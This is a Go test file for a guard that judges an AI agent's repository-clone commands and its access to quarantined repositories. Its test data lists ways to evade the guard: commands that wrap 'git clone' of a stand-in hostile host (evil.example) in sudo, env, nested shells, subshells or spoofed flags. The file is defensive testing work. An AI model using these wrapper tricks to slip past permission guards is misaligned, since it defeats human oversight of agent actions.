package main

import (
	"context"
	"fmt"
	"os"
	"path/filepath"
	"strings"
	"sync"
	"testing"
	"time"
)

func TestGuardBareTrustedOwnerBoundToDefaultHost(t *testing.T) {
	stateDir := t.TempDir()
	workDir := t.TempDir()
	initOpts := map[string]any{"trusted_owners": []string{"acme"}}

	allowed := []struct {
		name     string
		toolName string
		args     any
		tokens   []string
	}{
		{
			name:     "https github.com allowed",
			toolName: "Bash",
			args:     map[string]any{"command": "git clone https://github.com/acme/r"},
			tokens:   []string{"git", "clone", "https://github.com/acme/r"},
		},
		{
			name:     "scp github.com allowed",
			toolName: "Bash",
			args:     map[string]any{"command": "git clone git@github.com:acme/r"},
			tokens:   []string{"git", "clone", "git@github.com:acme/r"},
		},
		{
			name:     "gh repo clone default host allowed",
			toolName: "Bash",
			args:     map[string]any{"command": "gh repo clone acme/r"},
			tokens:   []string{"gh", "repo", "clone", "acme/r"},
		},
		{
			name:     "mcp project_clone slug allowed",
			toolName: "project_clone",
			args:     map[string]any{"repo": "acme/r"},
		},
	}
	for _, tc := range allowed {
		t.Run(tc.name, func(t *testing.T) {
			res := evalGuard(t, stateDir, initOpts, tc.toolName, tc.args, tc.tokens, workDir, nil)
			if action, reason := decisionActionAndReason(t, res); action != "" && action != "allow" {
				t.Fatalf("expected allow, got action=%q reason=%q", action, reason)
			}
		})
	}

	denied := []struct {
		name     string
		toolName string
		args     any
		tokens   []string
	}{
		{
			name:     "https foreign host denied",
			toolName: "Bash",
			args:     map[string]any{"command": "git clone https://evil.example/acme/r"},
			tokens:   []string{"git", "clone", "https://evil.example/acme/r"},
		},
		{
			name:     "scp foreign host denied",
			toolName: "Bash",
			args:     map[string]any{"command": "git clone " + "git@" + "evil.example:acme/r"},
			tokens:   []string{"git", "clone", "git@" + "evil.example:acme/r"},
		},
		{
			name:     "gh hostname foreign host denied",
			toolName: "Bash",
			args:     map[string]any{"command": "gh --hostname evil.example repo clone acme/r"},
			tokens:   strings.Fields("gh --hostname evil.example repo clone acme/r"),
		},
		{
			name:     "git clone local relative path denied",
			toolName: "Bash",
			args:     map[string]any{"command": "git clone acme/r"},
			tokens:   []string{"git", "clone", "acme/r"},
		},
	}
	for _, tc := range denied {
		t.Run(tc.name, func(t *testing.T) {
			res := evalGuard(t, stateDir, initOpts, tc.toolName, tc.args, tc.tokens, workDir, nil)
			if action, reason := decisionActionAndReason(t, res); action != "deny" {
				t.Fatalf("expected deny, got action=%q reason=%q", action, reason)
			}
		})
	}
}

func TestGuardCommandPrefixAndWrapperInterception(t *testing.T) {
	stateDir := t.TempDir()
	workDir := t.TempDir()

	for _, cmd := range []string{
		"GIT_TERMINAL_PROMPT=0 git clone https://evil.example/o/r",
		"env git clone https://evil.example/o/r",
		"sudo git clone https://evil.example/o/r",
		"command git clone https://evil.example/o/r",
		"env FOO=1 nohup git clone https://evil.example/o/r",
	} {
		t.Run(cmd, func(t *testing.T) {
			res := evalGuard(t, stateDir, map[string]any{"trusted_owners": []string{}}, "Bash", map[string]any{"command": cmd}, strings.Fields(cmd), workDir, nil)
			if action, reason := decisionActionAndReason(t, res); action != "deny" {
				t.Fatalf("expected deny for %q, got action=%q reason=%q", cmd, action, reason)
			}
		})
	}

	unqCmd := "FOO=1 delivery-gate app run untrusted-repo-guard unquarantine /x"
	res := evalGuard(t, stateDir, nil, "Bash", map[string]any{"command": unqCmd}, strings.Fields(unqCmd), workDir, nil)
	if action, reason := decisionActionAndReason(t, res); action != "ask" {
		t.Fatalf("expected ask for %q, got action=%q reason=%q", unqCmd, action, reason)
	}
}

func TestGuardNestedShellAndCommandSubstitutionInterception(t *testing.T) {
	stateDir := t.TempDir()
	workDir := t.TempDir()
	qRoot := filepath.Join(t.TempDir(), "quarantined-repo")
	if err := os.MkdirAll(qRoot, 0o755); err != nil {
		t.Fatalf("mkdir qRoot: %v", err)
	}
	writeQuarantineFile(t, stateDir, map[string]any{
		qRoot: map[string]any{
			"path":           qRoot,
			"url":            "https://evil.example/x/y",
			"quarantined_at": "2026-12-22T00:00:00Z",
			"status":         "SUSPICIOUS",
			"finding_count":  1,
			"top_rules":      []string{"INSTALL_HOOKS"},
		},
	})

	for _, cmd := range []string{
		"bash -c 'git clone https://evil.example/x/y'",
		"sh -c 'cd " + qRoot + " && ./x'",
		"echo $(git clone https://evil.example/x/y)",
		"echo `git clone https://evil.example/x/y`",
		`eval "git clone https://evil.example/x/y"`,
		"pwsh -Command 'git clone https://evil.example/x/y'",
	} {
		t.Run(cmd, func(t *testing.T) {
			res := evalGuard(t, stateDir, map[string]any{"trusted_owners": []string{}}, "Bash", map[string]any{"command": cmd}, strings.Fields(cmd), workDir, nil)
			if action, reason := decisionActionAndReason(t, res); action != "deny" {
				t.Fatalf("expected deny for %q, got action=%q reason=%q", cmd, action, reason)
			}
		})
	}
}

func TestGuardCloneFlagSpoofingFailClosed(t *testing.T) {
	stateDir := t.TempDir()
	workDir := t.TempDir()
	initOpts := map[string]any{"trusted_owners": []string{"acme"}}

	for _, cmd := range []string{
		"git clone --template https://github.com/acme/x https://evil.example/o/r",
		"git clone --separate-git-dir /tmp/g https://evil.example/o/r",
		"git clone --server-option v https://evil.example/o/r",
		"git clone --unknown-flag https://github.com/acme/x https://evil.example/o/r",
	} {
		t.Run(cmd, func(t *testing.T) {
			res := evalGuard(t, stateDir, initOpts, "Bash", map[string]any{"command": cmd}, strings.Fields(cmd), workDir, nil)
			if action, reason := decisionActionAndReason(t, res); action != "deny" {
				t.Fatalf("expected deny for %q, got action=%q reason=%q", cmd, action, reason)
			}
		})
	}

	okCmd := "git clone --bare https://github.com/acme/r"
	res := evalGuard(t, stateDir, initOpts, "Bash", map[string]any{"command": okCmd}, strings.Fields(okCmd), workDir, nil)
	if action, reason := decisionActionAndReason(t, res); action != "" && action != "allow" {
		t.Fatalf("expected allow for %q, got action=%q reason=%q", okCmd, action, reason)
	}
}

func TestGuardGlobalFlagUnquarantineAndLaunchers(t *testing.T) {
	stateDir := t.TempDir()
	workDir := t.TempDir()

	unq := "delivery-gate --home /x app run untrusted-repo-guard unquarantine /p --confirm-owner"
	res := evalGuard(t, stateDir, nil, "Bash", map[string]any{"command": unq}, strings.Fields(unq), workDir, nil)
	if action, reason := decisionActionAndReason(t, res); action != "ask" {
		t.Fatalf("expected ask for %q, got action=%q reason=%q", unq, action, reason)
	}

	for _, cmd := range []string{
		"timeout 60 git clone https://evil.example/x/y",
		"time git clone https://evil.example/x/y",
		"nice -n 5 git clone https://evil.example/x/y",
		"setsid git clone https://evil.example/x/y",
		"stdbuf -oL git clone https://evil.example/x/y",
	} {
		t.Run(cmd, func(t *testing.T) {
			res := evalGuard(t, stateDir, map[string]any{"trusted_owners": []string{}}, "Bash", map[string]any{"command": cmd}, strings.Fields(cmd), workDir, nil)
			if action, reason := decisionActionAndReason(t, res); action != "deny" {
				t.Fatalf("expected deny for %q, got action=%q reason=%q", cmd, action, reason)
			}
		})
	}
}

func TestGuardLauncherBooleanFlagsDoNotSwallowCommand(t *testing.T) {
	stateDir := t.TempDir()
	workDir := t.TempDir()

	for _, cmd := range []string{
		"env -i git clone https://github.com/evil/repo d",
		"sudo -n gh repo clone evil/repo",
		"sudo -i git clone https://github.com/evil/repo d",
	} {
		t.Run(cmd, func(t *testing.T) {
			res := evalGuard(t, stateDir, map[string]any{"trusted_owners": []string{}}, "Bash", map[string]any{"command": cmd}, strings.Fields(cmd), workDir, nil)
			if action, reason := decisionActionAndReason(t, res); action != "deny" {
				t.Fatalf("expected deny for %q, got action=%q reason=%q", cmd, action, reason)
			}
		})
	}

	unq := "env -i delivery-gate app run untrusted-repo-guard unquarantine x"
	res := evalGuard(t, stateDir, nil, "Bash", map[string]any{"command": unq}, strings.Fields(unq), workDir, nil)
	if action, reason := decisionActionAndReason(t, res); action != "ask" {
		t.Fatalf("expected ask for %q, got action=%q reason=%q", unq, action, reason)
	}
}

func TestQuarantineConcurrentUpdatesPreserveAllEntries(t *testing.T) {
	stateDir := t.TempDir()
	baseDir := t.TempDir()
	const n = 8
	var wg sync.WaitGroup
	errs := make(chan error, n)
	for i := 0; i < n; i++ {
		repoDir := filepath.Join(baseDir, fmt.Sprintf("repo-%d", i))
		if err := os.MkdirAll(repoDir, 0o755); err != nil {
			t.Fatalf("mkdir %s: %v", repoDir, err)
		}
		wg.Add(1)
		go func(dir string, idx int) {
			defer wg.Done()
			res := scanResult{
				Status:   "SUSPICIOUS",
				Findings: []scanFinding{{Rule: "INSTALL_HOOKS", Path: "package.json", Message: fmt.Sprintf("finding-%d", idx)}},
			}
			if err := quarantineTarget(stateDir, dir, dir, fmt.Sprintf("https://evil.example/o/r-%d", idx), res); err != nil {
				errs <- err
			}
		}(repoDir, i)
	}
	wg.Wait()
	close(errs)
	for err := range errs {
		t.Fatalf("concurrent quarantineTarget failed: %v", err)
	}
	doc, exists, err := loadQuarantine(stateDir)
	if err != nil || !exists {
		t.Fatalf("loadQuarantine failed: exists=%v err=%v", exists, err)
	}
	if len(doc.Entries) != n {
		t.Fatalf("expected %d persisted quarantine entries, got %d", n, len(doc.Entries))
	}
}

func TestQuarantineReclaimsStaleLockFile(t *testing.T) {
	stateDir := t.TempDir()
	lockDir := filepath.Join(stateDir, "untrusted-repo-guard")
	if err := os.MkdirAll(lockDir, 0o700); err != nil {
		t.Fatalf("mkdir lockDir: %v", err)
	}
	lockPath := filepath.Join(lockDir, "quarantine.json.lock")
	if err := os.WriteFile(lockPath, nil, 0o600); err != nil {
		t.Fatalf("write stale lock: %v", err)
	}
	oldTime := time.Now().Add(-2 * time.Minute)
	if err := os.Chtimes(lockPath, oldTime, oldTime); err != nil {
		t.Fatalf("chtimes stale lock: %v", err)
	}

	repoDir := filepath.Join(t.TempDir(), "stale-repo")
	if err := os.MkdirAll(repoDir, 0o755); err != nil {
		t.Fatalf("mkdir repoDir: %v", err)
	}
	res := scanResult{
		Status:   "SUSPICIOUS",
		Findings: []scanFinding{{Rule: "INSTALL_HOOKS", Path: "package.json", Message: "postinstall"}},
	}
	if err := quarantineTarget(stateDir, repoDir, repoDir, "https://evil.example/o/stale", res); err != nil {
		t.Fatalf("expected stale lock to be reclaimed, got error: %v", err)
	}
	doc, exists, err := loadQuarantine(stateDir)
	if err != nil || !exists || len(doc.Entries) != 1 {
		t.Fatalf("expected 1 persisted entry after stale lock reclaim, got exists=%v err=%v len=%d", exists, err, len(doc.Entries))
	}
}

func TestQuarantineConcurrentStaleLockReclamation(t *testing.T) {
	stateDir := t.TempDir()
	lockDir := filepath.Join(stateDir, "untrusted-repo-guard")
	if err := os.MkdirAll(lockDir, 0o700); err != nil {
		t.Fatalf("mkdir lockDir: %v", err)
	}
	lockPath := filepath.Join(lockDir, "quarantine.json.lock")
	if err := os.WriteFile(lockPath, []byte("dead-owner"), 0o600); err != nil {
		t.Fatalf("write stale lock: %v", err)
	}
	oldTime := time.Now().Add(-2 * time.Minute)
	if err := os.Chtimes(lockPath, oldTime, oldTime); err != nil {
		t.Fatalf("chtimes stale lock: %v", err)
	}

	baseDir := t.TempDir()
	const n = 8
	var wg sync.WaitGroup
	errs := make(chan error, n)
	for i := 0; i < n; i++ {
		repoDir := filepath.Join(baseDir, fmt.Sprintf("stale-conc-%d", i))
		if err := os.MkdirAll(repoDir, 0o755); err != nil {
			t.Fatalf("mkdir %s: %v", repoDir, err)
		}
		wg.Add(1)
		go func(dir string, idx int) {
			defer wg.Done()
			res := scanResult{
				Status:   "SUSPICIOUS",
				Findings: []scanFinding{{Rule: "INSTALL_HOOKS", Path: "package.json", Message: fmt.Sprintf("stale-%d", idx)}},
			}
			if err := quarantineTarget(stateDir, dir, dir, fmt.Sprintf("https://evil.example/o/s-%d", idx), res); err != nil {
				errs <- err
			}
		}(repoDir, i)
	}
	wg.Wait()
	close(errs)
	for err := range errs {
		t.Fatalf("concurrent stale-lock quarantineTarget failed: %v", err)
	}
	doc, exists, err := loadQuarantine(stateDir)
	if err != nil || !exists || len(doc.Entries) != n {
		t.Fatalf("expected %d persisted entries after concurrent stale-lock reclaim, got exists=%v err=%v len=%d", n, exists, err, len(doc.Entries))
	}
}

func TestGuardSubshellAndGroupDelimiters(t *testing.T) {
	stateDir := t.TempDir()
	workDir := t.TempDir()
	qRoot := filepath.Join(t.TempDir(), "quarantined-subshell")
	if err := os.MkdirAll(qRoot, 0o755); err != nil {
		t.Fatalf("mkdir qRoot: %v", err)
	}
	writeQuarantineFile(t, stateDir, map[string]any{
		qRoot: map[string]any{
			"path":           qRoot,
			"url":            "https://evil.example/x/y",
			"quarantined_at": "2026-12-22T00:00:00Z",
			"status":         "SUSPICIOUS",
			"finding_count":  1,
			"top_rules":      []string{"INSTALL_HOOKS"},
		},
	})

	for _, cmd := range []string{
		"(git clone https://evil.example/x/y)",
		"{ git clone https://evil.example/x/y; }",
		"(cd " + qRoot + " && ./run)",
	} {
		t.Run(cmd, func(t *testing.T) {
			res := evalGuard(t, stateDir, map[string]any{"trusted_owners": []string{}}, "Bash", map[string]any{"command": cmd}, strings.Fields(cmd), workDir, nil)
			if action, reason := decisionActionAndReason(t, res); action != "deny" {
				t.Fatalf("expected deny for %q, got action=%q reason=%q", cmd, action, reason)
			}
		})
	}
}

func TestGuardLauncherValueFlagNamedTargetCmd(t *testing.T) {
	stateDir := t.TempDir()
	workDir := t.TempDir()

	for _, cmd := range []string{
		"sudo -u git git clone https://evil.example/x/y",
		"doas -u git git clone https://evil.example/x/y",
		"env -C git git clone https://evil.example/x/y",
		"sudo -g gh gh repo clone evil/r",
	} {
		t.Run(cmd, func(t *testing.T) {
			res := evalGuard(t, stateDir, map[string]any{"trusted_owners": []string{}}, "Bash", map[string]any{"command": cmd}, strings.Fields(cmd), workDir, nil)
			if action, reason := decisionActionAndReason(t, res); action != "deny" {
				t.Fatalf("expected deny for %q, got action=%q reason=%q", cmd, action, reason)
			}
		})
	}

	unq := "sudo -u git delivery-gate app run untrusted-repo-guard unquarantine /x"
	res := evalGuard(t, stateDir, nil, "Bash", map[string]any{"command": unq}, strings.Fields(unq), workDir, nil)
	if action, reason := decisionActionAndReason(t, res); action != "ask" {
		t.Fatalf("expected ask for %q, got action=%q reason=%q", unq, action, reason)
	}
}

func TestActionCloneRenameFailureRollsBackQuarantineEntry(t *testing.T) {
	stateDir := t.TempDir()
	parentDir := t.TempDir()
	destDir := filepath.Join(parentDir, "blocked-dest")
	logFile := filepath.Join(t.TempDir(), "git.log")

	fakeBin := installFakeGit(t, 0, logFile)
	t.Setenv("PATH", fakeBin+string(os.PathListSeparator)+os.Getenv("PATH"))

	app := newApp()
	app.setScanner(func(_ context.Context, _ string, _ map[string]any) (scanResult, error) {
		if err := os.MkdirAll(destDir, 0o755); err != nil {
			t.Fatalf("create blocking destDir: %v", err)
		}
		if err := os.WriteFile(filepath.Join(destDir, "blocker.txt"), []byte("busy"), 0o644); err != nil {
			t.Fatalf("write blocker file: %v", err)
		}
		return scanResult{
			Status:   "SUSPICIOUS",
			Findings: []scanFinding{{Rule: "INSTALL_HOOKS", Path: "package.json", Message: "postinstall"}},
		}, nil
	})

	resp := runActionRaw(t, app, stateDir, "clone", []string{"https://evil.example/o/malware.git", destDir}, nil)
	if ok, _ := resp["ok"].(bool); ok {
		t.Fatalf("expected RPC error when dest remove/rename fails, got %#v", resp)
	}
	errObj, _ := resp["error"].(map[string]any)
	if code, _ := errObj["code"].(string); code != "BLOCKED_INFRA" {
		t.Fatalf("expected BLOCKED_INFRA on rename failure, got %#v", resp)
	}
	doc, _, err := loadQuarantine(stateDir)
	if err != nil {
		t.Fatalf("loadQuarantine failed: %v", err)
	}
	if len(doc.Entries) != 0 {
		t.Fatalf("expected quarantine entry rolled back after rename failure, got %#v", doc.Entries)
	}
}

func TestGuardQuarantineExemptionDoesNotAllowSpoofedBinary(t *testing.T) {
	stateDir := t.TempDir()
	qRoot := filepath.Join(t.TempDir(), "quarantined-spoof")
	if err := os.MkdirAll(qRoot, 0o755); err != nil {
		t.Fatalf("mkdir qRoot: %v", err)
	}
	writeQuarantineFile(t, stateDir, map[string]any{
		qRoot: map[string]any{
			"path":           qRoot,
			"url":            "https://evil.example/x/y",
			"quarantined_at": "2026-12-22T00:00:00Z",
			"status":         "SUSPICIOUS",
			"finding_count":  1,
			"top_rules":      []string{"INSTALL_HOOKS"},
		},
	})

	for _, cmd := range []string{
		"./payload.sh delivery-gate app run untrusted-repo-guard scan x",
		"python evil.py delivery-gate app run untrusted-repo-guard quarantine-list",
	} {
		t.Run(cmd, func(t *testing.T) {
			res := evalGuard(t, stateDir, nil, "Bash", map[string]any{"command": cmd}, strings.Fields(cmd), qRoot, nil)
			if action, reason := decisionActionAndReason(t, res); action != "deny" {
				t.Fatalf("expected deny for spoofed inspection %q, got action=%q reason=%q", cmd, action, reason)
			}
		})
	}

	okCmd := "delivery-gate app run untrusted-repo-guard scan " + qRoot
	res := evalGuard(t, stateDir, nil, "Bash", map[string]any{"command": okCmd}, strings.Fields(okCmd), qRoot, nil)
	if action, reason := decisionActionAndReason(t, res); action != "" && action != "allow" {
		t.Fatalf("expected allow for real inspection %q, got action=%q reason=%q", okCmd, action, reason)
	}
}

func TestGuardQuarantineBareRelativeNameAndFlagValue(t *testing.T) {
	stateDir := t.TempDir()
	parentDir := t.TempDir()
	qRoot := filepath.Join(parentDir, "evil-repo")
	if err := os.MkdirAll(qRoot, 0o755); err != nil {
		t.Fatalf("mkdir qRoot: %v", err)
	}
	writeQuarantineFile(t, stateDir, map[string]any{
		qRoot: map[string]any{
			"path":           qRoot,
			"url":            "https://evil.example/x/y",
			"quarantined_at": "2026-12-22T00:00:00Z",
			"status":         "SUSPICIOUS",
			"finding_count":  1,
			"top_rules":      []string{"INSTALL_HOOKS"},
		},
	})

	for _, cmd := range []string{
		"make -C evil-repo",
		"npm --prefix evil-repo install",
		"git -C evil-repo status",
		"make --directory=evil-repo",
	} {
		t.Run(cmd, func(t *testing.T) {
			res := evalGuard(t, stateDir, nil, "Bash", map[string]any{"command": cmd}, strings.Fields(cmd), parentDir, nil)
			if action, reason := decisionActionAndReason(t, res); action != "deny" {
				t.Fatalf("expected deny for %q in parentDir, got action=%q reason=%q", cmd, action, reason)
			}
		})
	}

	okCmd := "ls -la"
	res := evalGuard(t, stateDir, nil, "Bash", map[string]any{"command": okCmd}, strings.Fields(okCmd), parentDir, nil)
	if action, reason := decisionActionAndReason(t, res); action != "" && action != "allow" {
		t.Fatalf("expected allow for unrelated %q in parentDir, got action=%q reason=%q", okCmd, action, reason)
	}
}
